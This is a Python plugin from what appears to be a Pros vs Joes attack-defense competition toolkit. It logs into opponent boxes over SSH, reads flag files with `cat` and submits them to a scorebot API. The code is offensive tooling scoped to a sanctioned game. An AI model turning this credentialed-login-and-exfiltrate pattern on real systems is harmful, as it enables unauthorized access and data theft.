"""
flagharvest - automated flag collection from opponent boxes.

SSHes into opponent targets, searches known flag paths, and optionally submits
to the scorebot API. Uses paramiko (install with the [ssh] extra).

PvJ-authorized offensive capability — collect flags from opponent infrastructure
only. Never run against our own machines.
"""
from __future__ import annotations

import json
import urllib.error
import urllib.request

from ..cartridge import Cartridge, CartridgeError
from ..ssh import connect


class FlagHarvest(Cartridge):
    NAME = "flagharvest"
    DESCRIPTION = "collect flags from opponent boxes and submit to scorebot"

    def _search_flags(self, session, search_paths: list[str]) -> list[dict]:
        """Search for flags on the target."""
        flags = []
        for pattern in search_paths:
            rc, out, _ = session.run(f"cat {pattern} 2>/dev/null")
            if rc == 0 and out.strip():
                for line in out.strip().splitlines():
                    flag = line.strip()
                    if flag:
                        flags.append({"path": pattern, "flag": flag})
        return flags

    def _submit_flag(self, flag: str, host: str, submit_url: str) -> str:
        """Submit a flag to the scorebot API."""
        body = json.dumps({"flag": flag, "host": host}).encode()
        req = urllib.request.Request(
            submit_url,
            data=body,
            headers={"Content-Type": "application/json"},
        )
        try:
            with urllib.request.urlopen(req, timeout=10) as resp:
                return resp.read().decode().strip()
        except urllib.error.URLError as e:
            return f"submit error: {e}"

    def run(self, target=None, user="root", password=None, key_file=None, **kwargs) -> dict:
        host = target or kwargs.get("host")
        if not host:
            raise CartridgeError("flagharvest needs target=<ip>")

        cfg = self.ctx.config
        user, password, key_file = self.ctx.resolve_creds(host, user, password, key_file)
        submit_url = kwargs.get("submit_url") or cfg.get("flags", "submit_url")
        search_paths = cfg.list("flags", "search_paths")

        self.ctx.log.info(f"flagharvest: searching {host} for flags")
        session = connect(host, user, password, key_file, log=self.ctx.log)
        try:
            flags = self._search_flags(session, search_paths)
            self.ctx.log.info(f"flagharvest: found {len(flags)} flag(s) on {host}")

            submitted = []
            if submit_url and flags:
                for f in flags:
                    result = self._submit_flag(f["flag"], host, submit_url)
                    submitted.append({**f, "submit_result": result})
                    self.ctx.log.info(f"flagharvest: submitted {f['flag'][:8]}... -> {result}")
            else:
                submitted = flags

            return {"host": host, "flags": submitted, "count": len(flags),
                    "submitted": bool(submit_url and flags)}
        finally:
            session.close()
